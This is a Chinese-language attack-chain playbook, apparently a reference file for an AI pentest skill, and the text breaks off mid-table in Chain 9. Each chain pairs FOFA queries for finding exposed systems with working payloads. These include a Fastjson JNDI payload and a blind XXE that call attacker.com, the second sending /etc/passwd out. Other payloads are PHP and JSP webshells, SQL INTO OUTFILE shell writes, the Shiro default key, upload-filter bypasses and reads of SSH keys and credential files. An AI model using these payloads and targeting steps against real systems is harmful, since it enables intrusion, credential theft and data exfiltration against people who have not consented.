# 攻击链组合指南 (Attack Chain Combinations Guide)

> 本指南为 AIPOC 技能的攻击链参考文件。总结了 poc-lib (https://github.com/yangyu91/poc-lib) 中 7468 条真实 POC 条目中观察到的 10 种常见攻击链组合模式。每个攻击链包含流程图、前提条件、POC ID 映射、逐步执行逻辑和来源参考 URL。
>
> **声明**: 本指南仅供授权安全研究和测试使用。所有攻击链演练必须在授权范围内进行。

---

## 目录

1. [Chain 1: 认证绕过 → SQL注入 → RCE](#chain-1-认证绕过--sql注入--rce)
2. [Chain 2: 信息泄露 → 凭证窃取 → 登录 → RCE](#chain-2-信息泄露--凭证窃取--登录--rce)
3. [Chain 3: 文件读取 → 配置提取 → 内网访问](#chain-3-文件读取--配置提取--内网访问)
4. [Chain 4: SSRF → 内网服务利用](#chain-4-ssrf--内网服务利用)
5. [Chain 5: 反序列化 → 直接 RCE](#chain-5-反序列化--直接-rce)
6. [Chain 6: 文件上传 → Webshell → RCE](#chain-6-文件上传--webshell--rce)
7. [Chain 7: SQL注入 → 文件写入 → RCE](#chain-7-sql注入--文件写入--rce)
8. [Chain 8: XXE → 文件读取 → SSRF](#chain-8-xxe--文件读取--ssrf)
9. [Chain 9: 弱口令 → 管理员访问 → RCE](#chain-9-弱口令--管理员访问--rce)
10. [Chain 10: 未授权访问 → 敏感信息 → 横向移动](#chain-10-未授权访问--敏感信息--横向移动)
11. [攻击链选择决策矩阵](#攻击链选择决策矩阵)

---

## Chain 1: 认证绕过 → SQL注入 → RCE

### 链描述

通过绕过目标系统的身份认证机制，获取对需要登录才能访问的 SQL 注入端点的访问权限，然后利用 SQL 注入漏洞写入 webshell 或执行操作系统命令，最终实现远程代码执行 (RCE)。

### 流程图

```
[认证绕过]                [SQL注入]                 [RCE]
    |                         |                        |
    v                         v                        v
绕过登录机制  --->  访问受限SQL端点  --->  写入Webshell/执行命令
    |                         |                        |
    v                         v                        v
获取有效Session     注入恶意SQL语句      获取服务器控制权
```

### 前提条件

- 目标系统存在认证绕过漏洞 (如 Cookie 伪造、JWT 签名绕过、路径绕过)
- 绕过后可访问的页面存在 SQL 注入点
- 数据库用户具有 FILE 权限 (用于 INTO OUTFILE 写文件) 或支持堆叠查询执行命令
- Web 目录可写且路径已知

### POC ID 映射

| 步骤 | POC ID | 漏洞类型 | 产品/目标 | 来源 URL |
|------|--------|---------|----------|----------|
| 认证绕过 | 159 | 认证绕过 | 禅道 (ZenTao) | https://github.com/yangyu91/poc-lib/blob/main/by_type/认证绕过.md |
| SQL注入 | 禅道相关SQL注入条目 | SQL注入 | 禅道 (ZenTao) | https://github.com/yangyu91/poc-lib/blob/main/by_type/SQL注入.md |
| RCE | 禅道相关RCE条目 | RCE | 禅道 (ZenTao) | https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md |

> **说明**: 禅道系统在 poc-lib 中有多条记录，涵盖认证绕过、SQL 注入和 RCE，是此攻击链的经典案例。

### 逐步执行逻辑

1. **资产定位**: 使用 FOFA 定位禅道实例
   ```
   app="禅道" || body="zentaopms"
   ```

2. **认证绕过 (ID 159)**:
   - 访问禅道登录页面
   - 利用认证绕过漏洞 (如 Cookie 伪造或特定路径绕过)
   - 获取有效的管理员 Session

3. **SQL 注入**:
   - 使用绕过获取的 Session 访问受限页面
   - 定位 SQL 注入端点 (如搜索功能、报表功能)
   - 构造注入 payload 验证注入存在

4. **RCE 提权**:
   - **方法A (INTO OUTFILE)**: 利用 `SELECT ... INTO OUTFILE '/var/www/html/shell.php'` 写入 webshell
   - **方法B (堆叠查询)**: 如果数据库支持堆叠查询且可执行系统命令 (如 PostgreSQL 的 `COPY ... FROM PROGRAM`)
   - **方法C (UDF)**: 通过 SQL 注入写入 UDF (User Defined Function) 实现命令执行

5. **验证**: 访问 webshell 执行 `id` / `whoami` 确认权限

### 来源参考 URL

- 认证绕过: https://github.com/yangyu91/poc-lib/blob/main/by_type/认证绕过.md (搜索 ID 159)
- SQL注入: https://github.com/yangyu91/poc-lib/blob/main/by_type/SQL注入.md
- RCE: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md

---

## Chain 2: 信息泄露 → 凭证窃取 → 登录 → RCE

### 链描述

发现目标系统暴露的配置文件、用户列表或数据库备份等敏感信息，从中提取凭证 (用户名/密码、API Key)，使用这些凭证登录管理后台，然后利用后台的文件上传或命令执行功能实现 RCE。

### 流程图

```
[信息泄露]              [凭证窃取]              [登录]               [RCE]
    |                       |                     |                    |
    v                       v                     v                    v
发现暴露的配置  --->  提取用户名/密码  --->  登录管理后台  --->  文件上传/命令执行
    |                       |                     |                    |
    v                       v                     v                    v
web.config           数据库凭证              获取管理员权限         获取服务器控制权
application.yml      API密钥
用户列表文件          默认密码
```

### 前提条件

- 目标系统存在信息泄露漏洞 (配置文件暴露、备份文件暴露、用户列表暴露)
- 泄露的信息中包含可用的凭证
- 凭证对应的账号有足够权限访问后台管理功能
- 后台存在文件上传或命令执行功能

### POC ID 映射

| 步骤 | 漏洞类型 | 产品/目标 | poc-lib 条目数 | 来源 URL |
|------|---------|----------|---------------|----------|
| 信息泄露 | 信息泄露 | 各类OA/ERP系统 | 488条 | https://github.com/yangyu91/poc-lib/blob/main/by_type/信息泄露.md |
| 凭证窃取 | 信息泄露 | 暴露的用户列表/配置文件 | - | 同上 |
| 登录 | 弱口令 | 使用窃取的凭证登录 | 196条 | https://github.com/yangyu91/poc-lib/blob/main/by_type/弱口令.md |
| RCE | 文件上传/RCE | 后台文件上传功能 | 698条/1860条 | https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md |

### 逐步执行逻辑

1. **信息泄露发现**:
   - 使用 FOFA 定位目标系统
   - 尝试访问常见敏感路径:
     - `/WEB-INF/web.xml` (Java 应用配置)
     - `/application.properties` / `/application.yml` (Spring Boot 配置)
     - `/config/database.yml` (数据库配置)
     - `/backup.sql` / `/dump.sql` (数据库备份)
     - `/api/users` / `/user/list` (用户列表接口)
     - `/.env` (环境变量文件)
     - `/web.config` (.NET 应用配置)

2. **凭证提取**:
   - 从配置文件中提取数据库连接字符串 (含用户名密码)
   - 从用户列表中提取账号信息
   - 从 `.env` 文件中提取 API Key 和密钥
   - 从备份文件中提取用户密码哈希或明文

3. **登录管理后台**:
   - 使用窃取的凭证尝试登录目标管理后台
   - 如果获取的是数据库凭证，尝试通过数据库直接修改管理员密码
   - 验证登录后的权限级别

4. **RCE 实现**:
   - **文件上传**: 在后台找到文件上传功能，上传 webshell (如 `.jsp`, `.php`, `.aspx`)
   - **命令执行**: 某些后台直接提供命令执行功能 (如定时任务、系统设置)
   - **模板编辑**: 如果后台有模板编辑功能，修改模板文件写入恶意代码

5. **验证**: 访问 webshell 或执行命令确认 RCE

### 来源参考 URL

- 信息泄露: https://github.com/yangyu91/poc-lib/blob/main/by_type/信息泄露.md
- 弱口令: https://github.com/yangyu91/poc-lib/blob/main/by_type/弱口令.md
- 文件上传: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md
- RCE: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md

---

## Chain 3: 文件读取 → 配置提取 → 内网访问

### 链描述

利用任意文件读取漏洞读取服务器上的配置文件，从中提取数据库凭证、内网 IP、API 密钥等敏感信息，然后利用这些信息访问内网服务或数据库，实现进一步渗透。

### 流程图

```
[文件读取]               [配置提取]              [内网访问]
    |                        |                       |
    v                        v                       v
任意文件读取  --->  读取配置文件  --->  内网服务访问
    |                        |                       |
    v                        v                       v
/etc/passwd             数据库凭证           数据库操作
web.config              内网IP地址           内网API调用
application.yml         API密钥              内网横向移动
```

### 前提条件

- 目标系统存在任意文件读取漏洞 (路径遍历、文件包含、SSRF 文件读取等)
- 配置文件路径已知或可猜测
- 读取到的凭证可用于访问内网服务
- 目标服务器可访问内网资源

### POC ID 映射

| 步骤 | 漏洞类型 | 产品/目标 | poc-lib 条目数 | 来源 URL |
|------|---------|----------|---------------|----------|
| 文件读取 | 文件读取 | 各类Web应用 | 1173条 | https://github.com/yangyu91/poc-lib/blob/main/by_type/文件读取.md |
| 配置提取 | 文件读取 | 配置文件路径 | - | 同上 |
| 内网访问 | SSRF/文件读取 | 内网服务 | 91条/1173条 | https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md |

### 逐步执行逻辑

1. **文件读取漏洞利用**:
   - 使用 FOFA 定位目标系统
   - 识别文件读取漏洞点 (如 `?file=`, `?path=`, `?filename=` 参数)
   - 构造路径遍历 payload:
     ```
     ?file=../../../../etc/passwd
     ?file=../../../../etc/shadow
     ?path=/proc/self/environ
     ```

2. **配置文件读取** (按应用类型):

   **Java 应用**:
   ```
   /WEB-INF/web.xml              -- 应用配置
   /WEB-INF/classes/application.properties  -- Spring配置
   /WEB-INF/classes/jdbc.properties        -- 数据库配置
   ```

   **.NET 应用**:
   ```
   /web.config                   -- 应用配置(含数据库连接字符串)
   /bin/web.config               -- 备用配置
   ```

   **PHP 应用**:
   ```
   /etc/php.ini                  -- PHP配置
   /.env                         -- 环境变量
   /config/database.php          -- 数据库配置
   ```

   **通用**:
   ```
   /etc/passwd                   -- 系统用户
   /etc/shadow                   -- 密码哈希(需root)
   /root/.ssh/id_rsa             -- SSH私钥
   /proc/self/environ            -- 环境变量
   ```

3. **凭证与信息提取**:
   - 从配置文件提取数据库连接凭证
   - 提取内网服务 IP 和端口
   - 提取 API Key、Token 等认证信息
   - 提取 SSH 私钥

4. **内网访问与利用**:
   - 使用数据库凭证连接内网数据库
   - 使用 API Key 调用内网 API
   - 使用 SSH 私钥登录内网服务器
   - 根据发现的内网 IP 进行横向移动

5. **验证**: 确认内网服务可访问，提取进一步信息

### 常见配置文件路径速查

| 应用类型 | 配置文件路径 | 可提取信息 |
|----------|-------------|-----------|
| Spring Boot | `/application.yml` | DB凭证, Redis地址, API密钥 |
| Spring Boot | `/application.properties` | DB凭证, 配置项 |
| Tomcat | `/WEB-INF/web.xml` | Servlet配置, 数据源 |
| Nginx | `/etc/nginx/nginx.conf` | 反向代理配置, 内网IP |
| Apache | `/etc/httpd/httpd.conf` | 虚拟主机, 内网IP |
| MySQL | `/etc/my.cnf` | 数据库路径, 配置 |
| Redis | `/etc/redis/redis.conf` | Redis密码, 端口 |
| WordPress | `/wp-config.php` | DB凭证, 密钥 |
| 通用 | `/.env` | 所有环境变量 |
| 通用 | `/proc/self/environ` | 进程环境变量 |

### 来源参考 URL

- 文件读取: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件读取.md
- SSRF: https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md

---

## Chain 4: SSRF → 内网服务利用

### 链描述

利用服务端请求伪造 (SSRF) 漏洞访问目标内网中不可外部访问的服务 (如 Redis、MySQL、内部 API)，通过操作内网服务实现信息窃取或远程代码执行。

### 流程图

```
[SSRF]                  [内网服务利用]              [RCE/信息窃取]
    |                        |                          |
    v                        v                          v
发现SSRF漏洞  --->  访问内网服务  --->  Redis写Webshell
    |                        |             |            |
    v                        v             v            v
构造恶意URL           Redis (6379)    MySQL读取数据    内网API调用
                     MySQL (3306)
                     内部API
                     文件协议(file://)
```

### 前提条件

- 目标系统存在 SSRF 漏洞 (URL 参数可控、图片代理、Webhook 功能等)
- 目标服务器可访问内网资源
- 内网存在可利用的服务 (Redis 未授权、MySQL 远程连接、内部 API)
- SSRF 支持 gopher://、dict://、file:// 等协议 (深度利用)

### POC ID 映射

| 步骤 | POC ID | 漏洞类型 | 产品/目标 | 来源 URL |
|------|--------|---------|----------|----------|
| SSRF | 2644 | SSRF | XXL-JOB | https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md |
| Token泄露 | 2644 | SSRF | XXL-JOB | 同上 |
| 执行器访问 | - | 未授权访问 | XXL-JOB Executor | https://github.com/yangyu91/poc-lib/blob/main/by_type/未授权访问.md |
| RCE | - | RCE | XXL-JOB Executor | https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md |

### 逐步执行逻辑

1. **SSRF 漏洞发现**:
   - 定位目标系统中的 URL 参数 (如 `?url=`, `?image=`, `?target=`)
   - 构造 SSRF payload 验证漏洞:
     ```
     ?url=http://127.0.0.1:6379     -- 测试Redis
     ?url=http://127.0.0.1:3306     -- 测试MySQL
     ?url=http://内网IP:端口         -- 测试内网服务
     ```

2. **XXL-JOB SSRF 利用 (ID 2644)**:
   - 利用 XXL-JOB 的 SSRF 漏洞访问调度中心
   - 泄露 Executor 的 access token
   - 获取 Executor 的注册地址和端口

3. **内网服务探测**:
   - 使用 SSRF 探测内网存活主机和端口
   - 重点关注: Redis (6379), MySQL (3306), 内部API (8080/8443)
   - 利用 SSRF 读取内网服务 Banner 信息

4. **内网服务利用**:

   **Redis 未授权 (通过 SSRF)**:
   - 使用 gopher 协议发送 Redis 命令
   - 写入 SSH 公钥到 `/root/.ssh/authorized_keys`
   - 或写入 crontab 反弹 shell
   - 或写入 webshell 到 web 目录

   **MySQL (通过 SSRF)**:
   - 使用 gopher 协议发送 MySQL 协议数据包
   - 执行 `SELECT ... INTO OUTFILE` 写 webshell
   - 或读取数据库中的敏感数据

   **内部 API (通过 SSRF)**:
   - 直接调用内部 API 获取敏感数据
   - 利用内部 API 的功能 (如命令执行接口)

5. **RCE 实现**:
   - 通过 Redis 写入 webshell 或反弹 shell
   - 通过 XXL-JOB Executor 的任务执行功能运行任意命令
   - 通过内部 API 的命令执行功能

6. **验证**: 确认 RCE 成功，获取服务器权限

### SSRF 协议利用速查

| 协议 | 用途 | 示例 |
|------|------|------|
| `http://` | 基础HTTP请求 | `http://127.0.0.1:8080/` |
| `file://` | 读取本地文件 | `file:///etc/passwd` |
| `gopher://` | 发送任意TCP数据 | `gopher://127.0.0.1:6379/_*3%0d%0a...` |
| `dict://` | DICT协议 | `dict://127.0.0.1:6379/info` |
| `ftp://` | FTP协议 | `ftp://127.0.0.1/` |
| `ldap://` | LDAP协议 | `ldap://127.0.0.1/` |

### 来源参考 URL

- SSRF: https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md (搜索 ID 2644)
- 未授权访问: https://github.com/yangyu91/poc-lib/blob/main/by_type/未授权访问.md
- RCE: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md

---

## Chain 5: 反序列化 → 直接 RCE

### 链描述

向目标的反序列化端点发送精心构造的序列化对象，在反序列化过程中触发恶意代码执行，直接实现远程代码执行 (RCE)。这是 Java 应用中最常见的高危攻击链，通常无需认证即可利用。

### 流程图

```
[反序列化漏洞]              [Payload构造]              [直接RCE]
    |                          |                         |
    v                          v                         v
发现反序列化端点  --->  构造恶意序列化对象  --->  反序列化触发代码执行
    |                          |                         |
    v                          v                         v
识别序列化框架           Fastjson/Shiro/           获取服务器控制权
                       Struts2/CommonsCollections
```

### 前提条件

- 目标应用使用存在漏洞的序列化框架
- 反序列化端点可被外部访问 (通常无需认证)
- 目标网络可出网 (用于 LDAP/RMI 远程类加载) 或支持本地 gadget chain

### POC ID 映射

| 漏洞框架 | 漏洞类型 | 典型漏洞 | poc-lib 来源 URL |
|----------|---------|---------|-----------------|
| Fastjson | 反序列化 | Fastjson 1.2.47 RCE | https://github.com/yangyu91/poc-lib/blob/main/by_type/反序列化.md |
| Shiro | 反序列化 | Shiro rememberMe 反序列化 | 同上 |
| Struts2 | RCE | Struts2 OGNL 注入 | https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md |
| CommonsCollections | 反序列化 | Java CC链反序列化 | https://github.com/yangyu91/poc-lib/blob/main/by_type/反序列化.md |
| XStream | 反序列化 | XStream 反序列化 | 同上 |
| Jackson | 反序列化 | Jackson 反序列化 | 同上 |

> **说明**: poc-lib 中反序列化类型共 139 条记录，是 P0 优先级漏洞类型。

### 逐步执行逻辑

1. **反序列化端点识别**:
   - 使用 FOFA 定位可能存在反序列化的应用:
     ```
     app="Shiro"          -- Apache Shiro
     app="Struts2"         -- Apache Struts2
     body="fastjson"       -- Fastjson
     ```
   - 识别序列化特征:
     - Cookie 中的 `rememberMe=deleteMe` (Shiro)
     - 请求体中的 JSON 且含 `@type` (Fastjson)
     - Content-Type 为 `application/x-java-serialized-object` (Java原生序列化)
     - OGNL 表达式参数 (Struts2)

2. **Payload 构造**:

   **Fastjson 1.2.47 RCE**:
   - 构造含 `@type` 的 JSON payload
   - 利用缓存绕过 autoType 检查
   - 通过 JNDI/LDAP 加载远程恶意类
   ```json
   {"name":{"@type":"java.lang.Class","val":"com.sun.rowset.JdbcRowSetImpl"},
    "x":{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://attacker.com/Exploit","autoCommit":true}}
   ```

   **Shiro 反序列化**:
   - 获取 Shiro 的默认密钥 (默认: `kPH+bIxk5D2deZiIxcaaaA==`)
   - 使用 CommonsCollections gadget chain 构造序列化对象
   - AES 加密 + Base64 编码
   - 设置为 `rememberMe` Cookie 值

   **Struts2 OGNL 注入**:
   - 识别 Struts2 版本
   - 构造对应的 OGNL 表达式 payload
   - 通过参数注入触发 OGNL 执行

3. **利用方式选择**:
   - **出网环境**: 使用 JNDI/LDAP 远程类加载 (Fastjson, Shiro)
   - **不出网环境**: 使用本地 gadget chain (CommonsCollections, CommonsBeanutils)
   - **Tomcat 环境**: 使用 Tomcat 内存马实现持久化

4. **RCE 执行**:
   - 发送构造好的 payload
   - 触发反序列化执行恶意代码
   - 获取服务器控制权

5. **验证**: 执行 `id` / `whoami` 确认权限

### 常见反序列化漏洞速查

| 框架 | 检测特征 | 默认密钥/条件 | 利用方式 |
|------|---------|-------------|---------|
| Fastjson | 请求体含 `@type` | 版本 < 1.2.47 | JNDI注入 |
| Shiro | Cookie含 `rememberMe` | 默认密钥 `kPH+bIxk5D2deZiIxcaaaA==` | CC链/CB链 |
| Struts2 | OGNL参数 | 特定版本 | OGNL表达式 |
| Log4j2 | `${jndi:}` | 版本 2.0-2.14.1 | JNDI注入 |
| XStream | XML含 `java.` | 版本 < 1.4.16 | 反序列化链 |

### 来源参考 URL

- 反序列化: https://github.com/yangyu91/poc-lib/blob/main/by_type/反序列化.md
- RCE: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md

---

## Chain 6: 文件上传 → Webshell → RCE

### 链描述

通过目标系统的文件上传漏洞上传 webshell (木马文件)，然后访问上传的 webshell 文件获取命令执行权限，实现远程代码执行。这是 OA 系统和 CMS 系统中最常见的攻击链。

### 流程图

```
[文件上传漏洞]            [Webshell上传]            [RCE]
    |                        |                       |
    v                        v                       v
发现上传端点  --->  绕过限制上传木马  --->  访问Webshell执行命令
    |                        |                       |
    v                        v                       v
识别上传功能           绕过类型检查           获取服务器控制权
                      绕过路径限制
```

### 前提条件

- 目标系统存在文件上传功能 (可能需要登录)
- 上传限制可被绕过 (文件类型检查、文件大小限制、路径限制)
- 上传的文件可被 Web 服务器解析执行
- 上传文件路径可知或可猜测

### POC ID 映射

| 产品类型 | 漏洞类型 | poc-lib 条目数 | 来源 URL |
|----------|---------|---------------|----------|
| 各类OA系统 | 文件上传 | 698条 | https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md |
| 世邦通信 | 文件上传 | - | 同上 (icon_hash="-1830859634") |
| 通达OA | 文件上传 | 多条 | 同上 |
| 致远OA | 文件上传 | 多条 | 同上 |
| 泛微OA | 文件上传 | 多条 | 同上 |

> **说明**: poc-lib 中文件上传类型共 698 条记录，是 P1 优先级漏洞类型，OA 系统是重灾区。

### 逐步执行逻辑

1. **文件上传功能发现**:
   - 使用 FOFA 定位目标系统
   - 识别文件上传功能 (头像上传、附件上传、文档上传)
   - 检查上传是否需要认证 (如需要，先尝试认证绕过或弱口令)

2. **上传限制分析**:
   - 测试前端限制 (JavaScript 验证，直接绕过)
   - 测试后端文件类型检查 (Content-Type 修改)
   - 测试文件扩展名检查 (双扩展名、大小写、空格、::$DATA)
   - 测试文件内容检查 (图片马: GIF89a + webshell)
   - 测试路径限制 (路径穿越: `../../`)

3. **绕过技术**:

   | 限制类型 | 绕过方法 |
   |----------|---------|
   | 前端JS验证 | 禁用JS / BurpSuite修改请求 |
   | Content-Type检查 | 修改为 `image/jpeg` 等 |
   | 扩展名黑名单 | `.phtml`, `.pht`, `.php5`, `.jsp`, `.jspx`, `.aspx` |
   | 扩展名白名单 | 双扩展名 `shell.jpg.php` |
   | 文件头检查 | 添加 `GIF89a` / `\x89PNG` 文件头 |
   | 路径限制 | 路径穿越 `../shell.php` |
   | 重命名检查 | `%00` 截断 (老版本PHP) |

4. **Webshell 上传**:
   - 构造 webshell 内容:
     ```php
     <?php @eval($_POST['cmd']); ?>           -- PHP一句话
     <%Runtime.getRuntime().exec(request.getParameter("cmd"));%>  -- JSP
     ```
   - 根据目标环境选择 webshell 类型 (PHP/JSP/ASPX)
   - 使用图片马绕过内容检查: `GIF89a<?php @eval($_POST['cmd']); ?>`

5. **Webshell 访问**:
   - 确定上传文件路径 (常见路径: `/upload/`, `/uploads/`, `/attachment/`, `/files/`)
   - 访问上传的 webshell
   - 使用蚁剑/冰蝎/哥斯拉 连接 webshell

6. **验证**: 执行 `id` / `whoami` 确认权限

### 来源参考 URL

- 文件上传: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md
- RCE: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md

---

## Chain 7: SQL注入 → 文件写入 → RCE

### 链描述

利用 SQL 注入漏洞的 `INTO OUTFILE` 功能将 webshell 写入 Web 目录，或通过 SQL 注入读取管理员凭证后登录后台实现 RCE。当数据库用户具有 FILE 权限且 Web 目录可写时可直接写 webshell。

### 流程图

```
[SQL注入]                [文件写入/凭证读取]          [RCE]
    |                         |                        |
    v                         v                        v
发现SQL注入  --->  INTO OUTFILE写Webshell  --->  访问Webshell
    |                    OR                     OR      |
    v               读取管理员凭证            后台RCE    v
注入验证                登录后台                      获取服务器控制权
```

### 前提条件

- 目标系统存在 SQL 注入漏洞
- 数据库用户具有 FILE 权限 (用于 INTO OUTFILE)
- `secure_file_priv` 配置允许写入 (MySQL)
- Web 目录路径已知且可写
- 或: 可通过 SQL 注入读取数据库中的管理员凭证

### POC ID 映射

| 步骤 | 漏洞类型 | 产品/目标 | poc-lib 条目数 | 来源 URL |
|------|---------|----------|---------------|----------|
| SQL注入 | SQL注入 | WordPress插件/各类CMS | 1630条 | https://github.com/yangyu91/poc-lib/blob/main/by_type/SQL注入.md |
| 文件写入 | SQL注入 | INTO OUTFILE | - | 同上 |
| RCE | 文件上传/RCE | Webshell执行 | 698条/1860条 | https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md |

> **说明**: poc-lib 中 SQL 注入类型共 1630 条记录，是 P1 优先级漏洞类型，数量仅次于 RCE。

### 逐步执行逻辑

1. **SQL 注入发现**:
   - 使用 FOFA 定位目标系统
   - 识别 SQL 注入点 (搜索功能、筛选功能、排序参数)
   - 使用 `'` / `"` / `and 1=1` / `and 1=2` 验证注入存在
   - 确定注入类型 (联合注入 / 布尔盲注 / 时间盲注 / 堆叠注入)

2. **数据库信息收集**:
   - 获取数据库版本: `@@version`
   - 获取当前用户: `current_user()`
   - 检查 FILE 权限: `SELECT file_priv FROM mysql.user WHERE user=current_user()`
   - 检查 `secure_file_priv`: `SELECT @@secure_file_priv`
   - 获取 Web 目录路径 (通过 @@basedir, @@datadir 推断)

3. **路径A: INTO OUTFILE 写 Webshell**:
   - 确认 `secure_file_priv` 为空或为 Web 目录
   - 构造写入 payload:
     ```sql
     UNION SELECT 1,'<?php @eval($_POST["cmd"]);?>',3 INTO OUTFILE '/var/www/html/shell.php'
     ```
   - 访问写入的 webshell

4. **路径B: 读取凭证 → 登录 → RCE**:
   - 读取管理员表:
     ```sql
     UNION SELECT username,password FROM users
     UNION SELECT user_login,user_pass FROM wp_users  -- WordPress
     ```
   - 破解密码哈希 (MD5/bcrypt) 或直接修改密码
   - 登录管理后台

5. **WordPress 特殊利用**:
   - 通过 SQL 注入获取 `wp_users` 表中的管理员凭证
   - 登录 WordPress 后台
   - 利用主题编辑器修改 `404.php` 写入 webshell:
     ```php
     <?php @eval($_POST['cmd']); ?>
     ```
   - 访问 `/?p=404` 触发 webshell

6. **验证**: 访问 webshell 执行 `id` / `whoami` 确认权限

### MySQL INTO OUTFILE 条件检查

| 条件 | 检查方法 | 要求 |
|------|---------|------|
| FILE权限 | `SELECT file_priv FROM mysql.user WHERE user=substring_index(user(),'@',1)` | `Y` |
| secure_file_priv | `SELECT @@secure_file_priv` | 空值或目标路径 |
| Web目录可写 | 尝试写入测试文件 | 目录权限可写 |
| 文件不存在 | OUTFILE 不能覆盖已有文件 | 目标文件不存在 |

### 来源参考 URL

- SQL注入: https://github.com/yangyu91/poc-lib/blob/main/by_type/SQL注入.md
- 文件上传: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件上传.md
- RCE: https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md

---

## Chain 8: XXE → 文件读取 → SSRF

### 链描述

利用 XML 外部实体注入 (XXE) 漏洞读取服务器本地文件或执行 SSRF 请求访问内网服务。XXE 通常出现在处理 XML 输入的接口中，可无需认证直接利用。

### 流程图

```
[XXE漏洞]               [文件读取]              [SSRF]
    |                       |                      |
    v                       v                      v
发现XML解析端点  --->  读取本地文件  --->  访问内网服务
    |                       |                      |
    v                       v                      v
注入外部实体           /etc/passwd           内网API/服务
                      web.config
                      application.properties
```

### 前提条件

- 目标系统存在接收 XML 输入的接口
- XML 解析器未禁用外部实体解析
- 目标应用使用存在 XXE 漏洞的 XML 解析库

### POC ID 映射

| 步骤 | POC ID | 漏洞类型 | 产品/目标 | 来源 URL |
|------|--------|---------|----------|----------|
| XXE | 128 | XXE | 用友NC | https://github.com/yangyu91/poc-lib/blob/main/by_type/XXE.md |
| 文件读取 | 128 | XXE | 用友NC | 同上 |
| SSRF | - | SSRF | 内网服务 | https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md |

> **说明**: poc-lib 中 XXE 类型共 57 条记录，是 P4 优先级漏洞类型。用友NC XXE (ID 128) 是典型案例。

### 逐步执行逻辑

1. **XXE 端点发现**:
   - 使用 FOFA 定位目标系统:
     ```
     app="用友-UFIDA-NC"    -- 用友NC
     ```
   - 识别接收 XML 输入的接口:
     - Content-Type 为 `application/xml` 或 `text/xml` 的接口
     - SOAP 接口 (`/services/`)
     - REST API 中的 XML body
     - 文件上传功能 (SVG, DOCX 等基于 XML 的格式)

2. **XXE 漏洞验证**:
   - 构造基础 XXE payload 测试:
     ```xml
     <?xml version="1.0" encoding="UTF-8"?>
     <!DOCTYPE foo [
       <!ENTITY xxe SYSTEM "file:///etc/passwd">
     ]>
     <root>&xxe;</root>
     ```
   - 观察响应中是否包含 `/etc/passwd` 的内容

3. **文件读取**:

   **有回显 XXE** (直接在响应中看到文件内容):
   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE foo [
     <!ENTITY xxe SYSTEM "file:///etc/passwd">
   ]>
   <foo>&xxe;</foo>
   ```

   **无回显 XXE (Blind XXE)** (使用 OOB 外带数据):
   ```xml
   <?xml version="1.0"?>
   <!DOCTYPE foo [
     <!ENTITY % file SYSTEM "file:///etc/passwd">
     <!ENTITY % dtd SYSTEM "http://attacker.com/evil.dtd">
     %dtd;
   ]>
   <foo>test</foo>
   ```
   
   攻击者服务器上的 evil.dtd:
   ```xml
   <!ENTITY % all "<!ENTITY send SYSTEM 'http://attacker.com/?data=%file;'>">
   %all;
   ```

4. **用友NC XXE 利用 (ID 128)**:
   - 定位用友NC的 XML 处理接口
   - 构造 XXE payload 读取配置文件
   - 提取数据库凭证和内网信息
   - 读取路径:
     ```
     file:///home/nc/ierp/bin/prop.xml          -- NC配置
     file:///home/nc/ierp/bin/customer.xml       -- 客户配置
     ```

5. **SSRF 利用**:
   - 使用 XXE 的 `SYSTEM` 标识符发起 SSRF:
     ```xml
     <!ENTITY xxe SYSTEM "http://127.0.0.1:6379/info">
     ```
   - 探测内网服务
   - 配合 gopher 协议攻击内网 Redis/MySQL

6. **验证**: 确认文件内容读取成功或内网服务可访问

### XXE 常见 Payload 速查

| 用途 | Payload |
|------|---------|
| 读文件 | `<!ENTITY x SYSTEM "file:///etc/passwd">` |
| 读PHP文件(Base64) | `<!ENTITY x SYSTEM "php://filter/read=convert.base64-encode/resource=index.php">` |
| HTTP请求 | `<!ENTITY x SYSTEM "http://internal:8080/api">` |
| 内网端口探测 | `<!ENTITY x SYSTEM "http://127.0.0.1:3306">` |

### 来源参考 URL

- XXE: https://github.com/yangyu91/poc-lib/blob/main/by_type/XXE.md (搜索 ID 128)
- SSRF: https://github.com/yangyu91/poc-lib/blob/main/by_type/SSRF.md
- 文件读取: https://github.com/yangyu91/poc-lib/blob/main/by_type/文件读取.md

---

## Chain 9: 弱口令 → 管理员访问 → RCE

### 链描述

使用默认密码或弱口令登录目标系统的管理后台，然后利用管理员权限下的文件上传、命令执行或代码执行功能实现 RCE。这是最简单但最有效的攻击链之一。

### 流程图

```
[弱口令]                [管理员访问]              [RCE]
    |                       |                       |
    v                       v                       v
尝试默认/弱口令  --->  登录管理后台  --->  文件上传/命令执行
    |                       |                       |
    v                       v                       v
admin/admin           获取管理员权限         获取服务器控制权
admin/123456
test/test
```

### 前提条件

- 目标系统使用默认密码或弱口令
- 管理员账号有足够权限访问后台功能
- 后台存在文件上传、命令执行或其他可利用功能
- 登录无验证码或验证码可绕过

### POC ID 映射

| 步骤 | POC ID | 漏洞类型 | 产品/目标 | 来源 URL |
|------|--------|---------|----------|----------|
| 弱口令 | 23 | 弱口令 | HertzBeat | https://github.com/yangyu91/poc-lib/blob/main/by_type/弱口令.md |
| 管理员访问 | 23 | 弱口令 | HertzBeat | 同上 |
| RCE | HertzBeat RCE条目 | RCE | HertzBeat | https://github.com/yangyu91/poc-lib/blob/main/by_type/RCE.md |

